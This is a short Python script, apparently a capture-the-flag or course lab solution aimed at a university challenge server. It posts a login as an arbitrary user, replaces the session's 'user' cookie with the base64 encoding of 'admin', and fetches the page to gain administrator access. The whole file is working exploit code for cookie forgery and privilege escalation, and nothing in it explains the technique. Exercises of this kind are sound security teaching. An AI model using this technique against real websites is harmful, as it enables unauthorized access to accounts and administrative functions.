import requests
import base64

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt:23056"
#"admin" in base64
admin = base64.b64encode(b"admin").decode()
print(admin)

s = requests.Session()
s.get(SERVER)

payload = {
    'username': "asd"
}
response = s.post(SERVER, data=payload)

for cookie in s.cookies:
    if cookie.name == "user":
        cookie.value = admin
response = s.get(SERVER)
print(response.text)